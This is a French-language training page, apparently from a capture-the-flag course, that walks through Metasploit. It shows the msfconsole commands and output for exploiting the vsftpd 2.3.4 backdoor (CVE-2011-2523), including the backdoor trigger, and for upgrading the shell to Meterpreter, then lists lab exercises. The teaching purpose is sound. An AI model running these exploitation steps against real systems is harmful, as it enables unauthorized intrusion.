Metasploit est un framework d'exploitation : il réunit des modules (recherche, exploits, charges utiles, post-exploitation)
derrière une seule console.

https://www.metasploit.com/

## Lancer la console

Depuis votre terminal (xterm) :

```
$ msfconsole
```

Quelques commandes utiles dans `msfconsole` :

- `ls`, `history` : comme dans un shell classique.
- `ping -c 1 127.0.0.1` : les commandes système passent directement.
- `back` : quitte le contexte du module en cours (`use`).

## Rechercher un module

```
msf6 > search vsftpd 2.3.4

Matching Modules
================

   #  Name                                   Disclosure Date  Rank       Check  Description
   -  ----                                   ---------------  ----       -----  -----------
   0  exploit/unix/ftp/vsftpd_234_backdoor   2011-07-03        excellent  No     VSFTPD v2.3.4 Backdoor Command Execution
```

`info 0` affiche le détail du module d'indice 0. Le classement (`Rank`) indique la fiabilité de l'exploit :

| Rank | Signification |
|---|---|
| Excellent | Ne fait jamais planter le service visé |
| Great | Détecte automatiquement la version et les options |
| Good | Fonctionne par défaut dans les cas courants |
| Normal | Dépend de la version exacte du service |
| Average | Difficile à exploiter de manière fiable |
| Low | Moins d'une fois sur deux |
| Manual | Instable, réglages manuels nécessaires |

## Choisir et configurer un module

```
msf6 > use exploit/unix/ftp/vsftpd_234_backdoor
msf6 exploit(unix/ftp/vsftpd_234_backdoor) > show options

msf6 exploit(unix/ftp/vsftpd_234_backdoor) > set RHOSTS 203.0.113.10
RHOSTS => 203.0.113.10
```

`setg` fixe une option pour tous les modules de la session (`RHOSTS` par exemple, si plusieurs modules visent la même cible).

## Charge utile (payload)

```
msf6 exploit(unix/ftp/vsftpd_234_backdoor) > show payloads
```

N'affiche que les charges **compatibles** avec le module choisi. Pour un exploit qui ouvre directement un interpréteur de
commandes (comme celui-ci), il n'y a souvent rien à configurer : le module gère lui-même la connexion. Pour d'autres
modules, on choisit entre un payload qui se connecte vers l'attaquant (`reverse_tcp`, le plus simple quand la cible est
derrière un pare-feu sortant permissif) et un qui attend une connexion entrante (`bind_tcp`).

## Lancer l'exploitation

```
msf6 exploit(unix/ftp/vsftpd_234_backdoor) > check
msf6 exploit(unix/ftp/vsftpd_234_backdoor) > exploit

[*] 203.0.113.10:21 - Banner: 220 (vsFTPd 2.3.4)
[*] 203.0.113.10:21 - USER: 331 Please specify the password.
[+] 203.0.113.10:21 - Backdoor service has been spawned, handling...
[+] 203.0.113.10:21 - UID: uid=2000(ftp) gid=0(root) groups=0(root)
[*] Found shell.
[*] Command shell session 1 opened (203.0.113.1:39279 -> 203.0.113.10:6200)

id
uid=2000(ftp) gid=0(root) groups=0(root)
exit
[*] 203.0.113.10 - Command shell session 1 closed.
```

`check` teste si la cible est vulnérable sans l'exploiter (seuls certains modules le permettent). Cet exemple vient de la
publication d'origine de la faille (CVE-2011-2523) : une porte dérobée a été insérée dans le code source de vsftpd entre le
30 juin et le 3 juillet 2011 ; elle s'active en envoyant un nom d'utilisateur contenant `:)`, et ouvre un interpréteur de
commandes sur le port 6200.

Sur les versions récentes de Metasploit, ce module ne suffit pas toujours à lui seul : son payload par défaut peut avoir
besoin d'outils absents de la cible (`show payloads` pour voir ceux disponibles), et `LHOST` est obligatoire. Voir la
page du [challenge](#c-ctf-metasploit-vsftpd-234) pour une commande qui fonctionne contre la cible fournie.

## Travailler dans une session

```
msf6 > sessions

Active sessions
===============

  Id  Name  Type          Information  Connection
  --  ----  ----          -----------  ----------
  1         shell unix     ftp @ cible  203.0.113.1:39279 -> 203.0.113.10:6200

msf6 > sessions -i 1
[*] Starting interaction with 1...
```

`Ctrl-Z` (ou `background`) repasse en arrière-plan sans fermer la session. Un simple shell se contrôle mal (pas
d'autocomplétion, tue facilement la connexion) : on peut le faire évoluer vers un **Meterpreter**, bien plus riche :

```
msf6 > background
msf6 > search shell_to_meterpreter
msf6 > use post/multi/manage/shell_to_meterpreter
msf6 post(multi/manage/shell_to_meterpreter) > show options
msf6 post(multi/manage/shell_to_meterpreter) > sessions -l
msf6 post(multi/manage/shell_to_meterpreter) > set SESSION 1
msf6 post(multi/manage/shell_to_meterpreter) > run
```

Une fois dans la nouvelle session Meterpreter :

```
msf6 > sessions -i 2
meterpreter > sysinfo
```

## Exercices

Lancez l'instance ci-dessous, puis attaquez-la depuis votre xterm avec `msfconsole` : c'est un vrai service, avec
cinq cibles distinctes (FTP, SSH, HTTP, IRC, MySQL) sur la même machine. Un ordre possible :

1. Reconnaissance : [SSH](#c-ctf-metasploit-ssh-version), [HTTP](#c-ctf-metasploit-http-version),
   [balayage de ports](#c-ctf-metasploit-portscan).
2. FTP : [accès anonyme](#c-ctf-metasploit-ftp-anonymous), [trouver le module vsftpd](#c-ctf-metasploit-vsftpd-module),
   [l'exploiter](#c-ctf-metasploit-vsftpd-234).
3. HTTP : [dossier caché](#c-ctf-metasploit-http-hidden).
4. IRC : [trouver le module UnrealIRCd](#c-ctf-metasploit-irc-module), [l'exploiter](#c-ctf-metasploit-unrealircd).
5. MySQL : [trouver le mot de passe](#c-ctf-metasploit-mysql-module), [lire la base](#c-ctf-metasploit-mysql).
6. Post-exploitation : [faire évoluer un shell en Meterpreter](#c-ctf-metasploit-shell-to-meterpreter).
